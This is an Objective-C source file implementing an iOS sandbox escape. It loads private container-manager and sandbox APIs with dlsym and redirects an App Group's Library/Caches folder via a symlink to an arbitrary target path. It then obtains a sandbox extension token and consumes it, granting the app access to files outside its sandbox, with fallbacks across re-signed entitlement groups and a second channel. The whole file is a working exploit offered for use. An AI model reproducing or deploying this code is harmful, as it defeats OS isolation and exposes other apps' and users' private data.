#import "WQLEscape.h"
#import "WQLBuildInfo.h"
#import "WQLAccess.h"
#import "WQLHotdog.h"
#import "WQLHotdogToken.h"
#import "WQLHotdogCarrier.h"
#import "WQLRouter.h"
#import "WQLLog.h"
#import <dlfcn.h>
#import <stdlib.h>
#import <stdarg.h>
#import <errno.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/mount.h>
#import <sys/sysctl.h>

#pragma mark - SecTask（读自身 entitlements）

// SecTask 属 Security.framework，这里显式声明避免头文件差异。
typedef struct __SecTask *SecTaskRef;
extern SecTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopyValueForEntitlement(SecTaskRef task,
                                                 CFStringRef entitlement,
                                                 CFErrorRef *error);

#pragma mark - 私有 API 类型

typedef void  *(*wql_query_create_t)(void);
typedef void   (*wql_query_set_class_t)(void *, uint64_t);
typedef void   (*wql_query_set_group_identifiers_t)(void *, void *);
typedef void   (*wql_query_set_flags_t)(void *, uint64_t);
typedef void   (*wql_query_set_part_t)(void *, uint64_t);
typedef void  *(*wql_query_get_single_result_t)(void *);
typedef void   (*wql_query_free_t)(void *);
typedef char  *(*wql_copy_sandbox_token_t)(void *);
typedef int64_t (*wql_sbx_consume_t)(const char *);
typedef int    (*wql_sbx_release_t)(int64_t);
typedef void  *(*wql_xpc_string_create_t)(const char *);
typedef void   (*wql_xpc_release_t)(void *);

static wql_query_create_t                gQueryCreate    = NULL;
static wql_query_set_class_t             gQuerySetClass  = NULL;
static wql_query_set_group_identifiers_t gQuerySetGroups = NULL;
static wql_query_set_flags_t             gQuerySetFlags  = NULL;
static wql_query_set_part_t              gQuerySetPart   = NULL;
static wql_query_get_single_result_t     gQueryGetSingle = NULL;
static wql_query_free_t                  gQueryFree      = NULL;
static wql_copy_sandbox_token_t          gCopyToken      = NULL;
static wql_sbx_consume_t                 gConsume        = NULL;
static wql_sbx_release_t                 gRelease        = NULL;
static wql_xpc_string_create_t           gXPCString      = NULL;
static wql_xpc_release_t                 gXPCRelease     = NULL;

static NSString *gPrepareError = nil;

static const uint64_t kPartCaches  = 3;
static const uint64_t kClassAppGrp = 7;
static const uint64_t kFlagDefault = 0x0000008000000000ULL;
static const uint64_t kFlagAlt     = 0x0000000800000000ULL;

@interface WQLEscape ()
@property (nonatomic, strong) NSRecursiveLock *lock;
/// 本会话里验证失败（容器不存在 / 建软链失败）的 group，后续直接跳过
@property (nonatomic, strong) NSMutableSet<NSString *> *badGroups;
/// 已确认可用的 group，选定后不再逐个探测
@property (nonatomic, copy) NSString *activeGroup;
- (void)vlog:(NSString *)fmt, ...;
- (uint64_t)preferredFlag;
- (NSString *)deviceModel;
- (int64_t)runQueryForGroup:(NSString *)group flags:(uint64_t)flags;
- (BOOL)swapCachesAtPath:(NSString *)caches toSymlink:(NSString *)target error:(NSError **)error;
- (BOOL)restoreCaches:(NSString *)caches;
/// entitlement 里全部 group.*（企业代签后这里是代签方的 group）
- (NSArray<NSString *> *)entitlementAppGroups;
/// 候选载体：强制指定 → Info.plist → entitlements，按顺序去重
- (NSArray<NSString *> *)candidateGroups;
- (NSURL *)containerURLForGroup:(NSString *)group;
@end

@implementation WQLEscape

+ (instancetype)shared {
    static WQLEscape *s = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        s = [WQLEscape new];
        s.lock = [NSRecursiveLock new];
        s.badGroups = [NSMutableSet set];
    });
    return s;
}

#pragma mark - 符号解析

- (BOOL)prepareWithError:(NSString **)error {
    static dispatch_once_t once;
    static BOOL ok = NO;
    dispatch_once(&once, ^{
        const char *containerLibs[] = {
            "/usr/lib/system/libsystem_containermanager.dylib",
            "/usr/lib/system/libsystem_container.dylib",
            NULL,
        };
        void *cl = NULL;
        for (int i = 0; containerLibs[i] && !cl; i++) {
            void *h = dlopen(containerLibs[i], RTLD_NOW | RTLD_LOCAL);
            if (!h) continue;
            if (dlsym(h, "container_query_create")) cl = h;
            else dlclose(h);
        }
        if (cl) {
            gQueryCreate    = (wql_query_create_t)dlsym(cl, "container_query_create");
            gQuerySetClass  = (wql_query_set_class_t)dlsym(cl, "container_query_set_class");
            gQuerySetGroups = (wql_query_set_group_identifiers_t)dlsym(cl, "container_query_set_group_identifiers");
            gQuerySetFlags  = (wql_query_set_flags_t)dlsym(cl, "container_query_operation_set_flags");
            gQuerySetPart   = (wql_query_set_part_t)dlsym(cl, "container_query_operation_set_part");
            gQueryGetSingle = (wql_query_get_single_result_t)dlsym(cl, "container_query_get_single_result");
            gQueryFree      = (wql_query_free_t)dlsym(cl, "container_query_free");
            gCopyToken      = (wql_copy_sandbox_token_t)dlsym(cl, "container_copy_sandbox_token");
        }

        const char *sbxLibs[] = {
            "/usr/lib/system/libsystem_sandbox.dylib",
            "/usr/lib/libsandbox.1.dylib",
            "/usr/lib/libSystem.B.dylib",
            NULL,
        };
        for (int i = 0; sbxLibs[i] && !gConsume; i++) {
            void *h = dlopen(sbxLibs[i], RTLD_NOW | RTLD_LOCAL);
            if (!h) continue;
            gConsume = (wql_sbx_consume_t)dlsym(h, "sandbox_extension_consume");
            if (gConsume) gRelease = (wql_sbx_release_t)dlsym(h, "sandbox_extension_release");
            else dlclose(h);
        }

        void *xl = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW | RTLD_LOCAL);
        void *xh = xl ? xl : RTLD_DEFAULT;
        gXPCString  = (wql_xpc_string_create_t)dlsym(xh, "xpc_string_create");
        gXPCRelease = (wql_xpc_release_t)dlsym(xh, "xpc_release");

        NSMutableArray *missing = [NSMutableArray array];
        if (!gQueryCreate)    [missing addObject:@"container_query_create"];
        if (!gQuerySetClass)  [missing addObject:@"container_query_set_class"];
        if (!gQuerySetGroups) [missing addObject:@"container_query_set_group_identifiers"];
        if (!gQuerySetFlags)  [missing addObject:@"container_query_operation_set_flags"];
        if (!gQuerySetPart)   [missing addObject:@"container_query_operation_set_part"];
        if (!gQueryGetSingle) [missing addObject:@"container_query_get_single_result"];
        if (!gQueryFree)      [missing addObject:@"container_query_free"];
        if (!gCopyToken)      [missing addObject:@"container_copy_sandbox_token"];
        if (!gConsume)        [missing addObject:@"sandbox_extension_consume"];
        if (!gXPCString)      [missing addObject:@"xpc_string_create"];

        if (missing.count) {
            gPrepareError = [NSString stringWithFormat:@"符号缺失: %@",
                             [missing componentsJoinedByString:@", "]];
            ok = NO;
        } else {
            gPrepareError = nil;
            ok = YES;
        }
    });

    if (!ok && error) *error = gPrepareError ?: @"符号解析失败";
    return ok;
}

- (NSString *)groupIdentifier {
    // 已经验证出可用 group 时直接用
    if (self.activeGroup.length) return self.activeGroup;
    // 关键：不能只拿第一个候选去判断「有没有共享目录」。
    // 自己签的包 Info.plist 写的是 group.com.jqkj.app，代签方的证书里是另一套
    // group；只测第一个会直接判死，连后面的逐个探测都走不到。
    // 这里按候选顺序找第一个「容器真实存在」的，并锁成 activeGroup。
    NSArray<NSString *> *c = [self candidateGroups];
    for (NSString *g in c) {
        if ([self containerURLForGroup:g]) {
            self.activeGroup = g;
            return g;
        }
    }
    return c.count ? c.firstObject : nil;
}

/// entitlement 里全部 group.*（企业代签后这里是代签方的 group）
- (NSArray<NSString *> *)entitlementAppGroups {
    SecTaskRef task = SecTaskCreateFromSelf(NULL);
    if (!task) return @[];

    NSMutableArray<NSString *> *out = [NSMutableArray array];
    CFTypeRef value = SecTaskCopyValueForEntitlement(
        task, CFSTR("com.apple.security.application-groups"), NULL);
    if (value) {
        if (CFGetTypeID(value) == CFArrayGetTypeID()) {
            CFArrayRef arr = (CFArrayRef)value;
            CFIndex n = CFArrayGetCount(arr);
            for (CFIndex i = 0; i < n; i++) {
                CFTypeRef item = CFArrayGetValueAtIndex(arr, i);
                if (!item || CFGetTypeID(item) != CFStringGetTypeID()) continue;
                NSString *s = (__bridge NSString *)item;
                if ([s hasPrefix:@"group."] && ![out containsObject:s]) [out addObject:s];
            }
        }
        CFRelease(value);
    }
    CFRelease(task);
    return out;
}

/// 候选载体：强制指定 → entitlements → Info.plist，按顺序去重。
/// entitlements 是「证书真正授权了什么」的地面真相，必须排在 Info.plist 前面：
/// 自己签的包里两者一致；代签包里 Info.plist 的 group 通常没被授权，
/// 放在前面只会白白浪费一次探测。
/// 代签方可能给多个 group，不能盲选第一个：有的 group 只是授权、
/// 容器没初始化，建不了 Library/Caches 软链，要逐个试。
- (NSArray<NSString *> *)candidateGroups {
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    if (_groupIdentifier.length) [out addObject:_groupIdentifier];

    for (NSString *g in [self entitlementAppGroups]) {
        if (![out containsObject:g]) [out addObject:g];
    }

    NSString *cfg = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"WQLAppGroup"];
    if (cfg.length && ![out containsObject:cfg]) [out addObject:cfg];

    return out;
}

- (NSURL *)containerURLForGroup:(NSString *)group {
    if (!group.length) return nil;
    return [[NSFileManager defaultManager]
            containerURLForSecurityApplicationGroupIdentifier:group];
}

- (NSURL *)groupContainerURL {
    NSString *g = self.groupIdentifier;
    if (!g.length) return nil;
    return [[NSFileManager defaultManager] containerURLForSecurityApplicationGroupIdentifier:g];
}

#pragma mark - 诊断

- (NSDictionary<NSString *, id> *)diagnostics {
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSURL *root = [self groupContainerURL];
    NSString *err = nil;
    BOOL symbols = [self prepareWithError:&err];
    return @{
        @"os": [NSString stringWithFormat:@"%ld.%ld.%ld",
                (long)v.majorVersion, (long)v.minorVersion, (long)v.patchVersion],
        @"device": [self deviceModel],
        @"group": self.groupIdentifier ?: @"(未配置)",
        @"groupPath": root.path ?: @"(nil)",
        @"groupOK": @(root != nil),
        @"groupCandidates": [self candidateGroups],
        @"entitlementGroups": [self entitlementAppGroups],
        @"symbolsOK": @(symbols),
        @"symbolsError": err ?: @"",
        @"flagsFirst": [NSString stringWithFormat:@"0x%llx",
                        (unsigned long long)[self preferredFlag]],
        @"build": [WQLBuildInfo buildNumber] ?: @"",
        @"wqOSSupported": @([WQLBuildInfo worseQueryOSSupported]),
        @"hotdog": [WQLHotdog statusLine] ?: @"",
        @"carrier": [WQLHotdogCarrier stateName] ?: @"",
        @"router": [WQLRouter report] ?: @"",
        @"effectiveActive": @([WQLHotdog effectiveActive]),
    };
}

- (void)vlog:(NSString *)fmt, ... {
    if (!self.verboseLogging) return;
    va_list args;
    va_start(args, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);
    WQLLogLine(@"%@", line);
}

- (uint64_t)preferredFlag {
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    return (v.majorVersion == 26) ? kFlagAlt : kFlagDefault;
}

- (NSString *)deviceModel {
    size_t size = 0;
    if (sysctlbyname("hw.machine", NULL, &size, NULL, 0) != 0 || size == 0) return @"?";
    char *buf = malloc(size);
    if (!buf) return @"?";
    NSString *model = @"?";
    if (sysctlbyname("hw.machine", buf, &size, NULL, 0) == 0) {
        NSString *m = [NSString stringWithUTF8String:buf];
        if (m) model = m;
    }
    free(buf);
    return model;
}

#pragma mark - 核心

- (int64_t)consumeExtensionForPath:(NSString *)path error:(NSString **)error {
    if (!path.length) {
        if (error) *error = @"目标路径为空";
        return WQLStatusTargetMissing;
    }
    if (![self prepareWithError:error]) return WQLStatusSymbolsMissing;

    // 统一决策矩阵：预检一次（wq / shim / carrier / XPC），再按测速结果决定谁先上
    [WQLRouter preflightIfNeeded];

    BOOL hdReady = [WQLHotdog effectiveActive] && [WQLHotdogToken supportsPath:path];
    // 测速择优：wq 可用但 hotd0g 明显更快时先签，省掉一次 wq 往返
    if (hdReady && [WQLRouter wqUsable] && [WQLRouter hotdogFirst]) {
        int64_t hd = [WQLRouter acquireHotdogForPath:path detail:NULL];
        if (hd > 0) {
            [[WQLAccess shared] noteProvider:WQLProviderHD];
            return hd;
        }
    }

    // 27.3 beta2+：worse_query 已被系统修复。影子档保持原行为（只给可识别的原因码），
    // 接管档才直接改走 hotd0g。
    if (![WQLBuildInfo worseQueryOSSupported]) {
        if (hdReady) {
            int64_t hd = [WQLRouter acquireHotdogForPath:path detail:NULL];
            if (hd > 0) {
                [[WQLAccess shared] noteProvider:WQLProviderHD];
                return hd;
            }
        }
        if (error) *error = @"worse_query 在本系统版本已被修复（27.3b2+）";
        return WQLStatusWQPatched;
    }

    struct stat st;
    errno = 0;
    if (lstat(path.fileSystemRepresentation, &st) != 0) {
        int e = errno;
        [self vlog:@"escape: lstat 失败 %@ errno=%d(%s)", path, e, strerror(e)];
        // hotd0g 正是为"打不开的路径"准备的：EPERM/EACCES 时不在这里判死
        if ((e == EPERM || e == EACCES) && hdReady) {
            int64_t hd = [WQLRouter acquireHotdogForPath:path detail:NULL];
            if (hd > 0) {
                [[WQLAccess shared] noteProvider:WQLProviderHD];
                return hd;
            }
        }
        if (error) {
            *error = [NSString stringWithFormat:@"lstat 失败 errno=%d(%s): %@",
                      e, strerror(e), path];
        }
        return WQLStatusTargetMissing;
    }

    NSString *target = path;
    while (target.length > 1 && [target hasSuffix:@"/"]) {
        target = [target substringToIndex:target.length - 1];
    }

    NSArray<NSString *> *candidates = [self candidateGroups];
    if (!candidates.count) {
        if (error) *error = @"未配置 App Group（entitlements 里也没有 group.*）";
        return WQLStatusNoGroup;
    }

    // 逐个探测：代签方可能给多个 group，只有能建 Library/Caches 软链的那个才能当载体。
    // 失败（容器不存在 / 建软链失败）就拉黑并试下一个；成功后记住，后续直接复用。
    int64_t lastStatus = WQLStatusNoGroup;
    NSString *lastErr = nil;
    NSInteger idx = 0;
    for (NSString *group in candidates) {
        idx++;
        if ([self.badGroups containsObject:group]) continue;

        NSURL *root = [self containerURLForGroup:group];
        if (!root) {
            [self.badGroups addObject:group];
            lastErr = [NSString stringWithFormat:@"App Group 容器不存在: %@", group];
            [self vlog:@"escape: 跳过 %@（候选 %ld/%lu，容器不存在）",
                  group, (long)idx, (unsigned long)candidates.count];
            continue;
        }

        NSString *caches = [[root URLByAppendingPathComponent:@"Library/Caches"] path];
        [self vlog:@"escape: target=%@ group=%@ root=%@", target, group, root.path];

        [self.lock lock];

        NSError *symErr = nil;
        if (![self swapCachesAtPath:caches toSymlink:target error:&symErr]) {
            [self restoreCaches:caches];
            [self.lock unlock];
            [self.badGroups addObject:group];
            lastStatus = WQLStatusSymlinkFailed;
            lastErr = [NSString stringWithFormat:@"建符号链接失败: %@",
                       symErr.localizedDescription ?: @"unknown"];
            [self vlog:@"escape: 跳过 %@（候选 %ld，建软链失败：%@）",
                  group, (long)idx, symErr.localizedDescription ?: @"?"];
            continue;
        }

        uint64_t first = [self preferredFlag];
        uint64_t second = (first == kFlagAlt) ? kFlagDefault : kFlagAlt;

        int64_t handle = [self runQueryForGroup:group flags:first];
        [self vlog:@"escape: %@ flags=0x%llx → %lld",
              group, (unsigned long long)first, (long long)handle];
        if (handle == WQLStatusQueryRejected || handle == WQLStatusTokenRefused) {
            int64_t retry = [self runQueryForGroup:group flags:second];
            [self vlog:@"escape: %@ flags=0x%llx → %lld",
                  group, (unsigned long long)second, (long long)retry];
            if (retry > 0) handle = retry;
        }

        [self restoreCaches:caches];
        [self.lock unlock];

        if (handle > 0) {
            self.activeGroup = group;
            [self vlog:@"escape: 使用 App Group %@（候选 %ld/%lu）",
                  group, (long)idx, (unsigned long)candidates.count];
            return handle;
        }

        lastStatus = handle;
        lastErr = [NSString stringWithFormat:@"%@ (group=%@)", [self describeStatus:handle], group];
        [self vlog:@"escape: 结果 %@ (target=%@ group=%@)",
              [self describeStatus:handle], target, group];

        // 建软链失败是「载体」问题，换下一个 group 还有机会；
        // QueryRejected / TokenRefused 是「目标容器」问题，换哪个 group 当载体都一样，
        // 直接收手，避免对每个 target 都把候选 group 全试一遍。
        if (handle == WQLStatusSymlinkFailed) {
            [self.badGroups addObject:group];
            continue;
        }
        // wq 被拒：接管档才允许 hotd0g 兜底（影子档原样返回）
        if (hdReady) {
            int64_t hd = [WQLRouter acquireHotdogForPath:path detail:NULL];
            if (hd > 0) {
                [[WQLAccess shared] noteProvider:WQLProviderHD];
                return hd;
            }
        }
        if (error) {
            *error = [lastErr stringByAppendingFormat:@" (target=%@)", target];
        }
        return handle;
    }

    // 所有候选 group 都失败：接管档再试一次 hotd0g
    if (hdReady) {
        int64_t hd = [WQLRouter acquireHotdogForPath:path detail:NULL];
        if (hd > 0) {
            [[WQLAccess shared] noteProvider:WQLProviderHD];
            return hd;
        }
    }
    if (error) {
        *error = lastErr ? [lastErr stringByAppendingFormat:@" (target=%@)", target]
                         : @"所有候选 App Group 都不可用";
    }
    return lastStatus;
}

- (int64_t)runQueryForGroup:(NSString *)group flags:(uint64_t)flags {
    CFAbsoluteTime t0 = CFAbsoluteTimeGetCurrent();
    void *q = gQueryCreate();
    if (!q) {
        [WQLRouter noteChannel:WQLChannelWorseQuery ok:NO seconds:0];
        return WQLStatusQueryCreateFailed;
    }

    gQuerySetClass(q, kClassAppGrp);

    void *ident = gXPCString ? gXPCString(group.UTF8String) : NULL;
    if (ident) gQuerySetGroups(q, ident);

    gQuerySetPart(q, kPartCaches);
    gQuerySetFlags(q, flags);

    int64_t out = WQLStatusQueryRejected;
    void *result = gQueryGetSingle(q);
    if (result) {
        char *token = gCopyToken(result);
        if (token) {
            int64_t h = gConsume(token);
            free(token);
            out = (h > 0) ? h : WQLStatusTokenRefused;
        } else {
            out = WQLStatusTokenRefused;
        }
    }

    gQueryFree(q);
    if (ident && gXPCRelease) gXPCRelease(ident);
    [WQLRouter noteChannel:WQLChannelWorseQuery ok:(out > 0)
                   seconds:CFAbsoluteTimeGetCurrent() - t0];
    return out;
}

- (BOOL)swapCachesAtPath:(NSString *)caches toSymlink:(NSString *)target error:(NSError **)error {
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:caches error:nil];
    return [fm createSymbolicLinkAtPath:caches withDestinationPath:target error:error];
}

- (BOOL)restoreCaches:(NSString *)caches {
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:caches error:nil];
    return [fm createDirectoryAtPath:caches withIntermediateDirectories:NO attributes:nil error:nil];
}

- (void)releaseHandle:(int64_t)handle {
    if (handle > 0 && gRelease) gRelease(handle);
}

- (NSString *)describeStatus:(int64_t)status {
    switch (status) {
        case WQLStatusNoGroup:           return @"App Group 不可用";
        case WQLStatusSymbolsMissing:    return @"私有 API 符号缺失（系统不支持）";
        case WQLStatusQueryCreateFailed: return @"container_query_create 返回 NULL";
        case WQLStatusSymlinkFailed:     return @"符号链接创建失败";
        case WQLStatusQueryRejected:     return @"查询被 containermanagerd 拒绝";
        case WQLStatusTokenRefused:      return @"内核拒绝签发 extension";
        case WQLStatusWQPatched:         return @"本版本已修复 worse_query（27.3b2+）";
        case WQLStatusTargetMissing:     return @"目标不存在";
        default:
            if (status > 0) return [NSString stringWithFormat:@"handle=%lld", (long long)status];
            return [NSString stringWithFormat:@"未知状态 %lld", (long long)status];
    }
}

@end
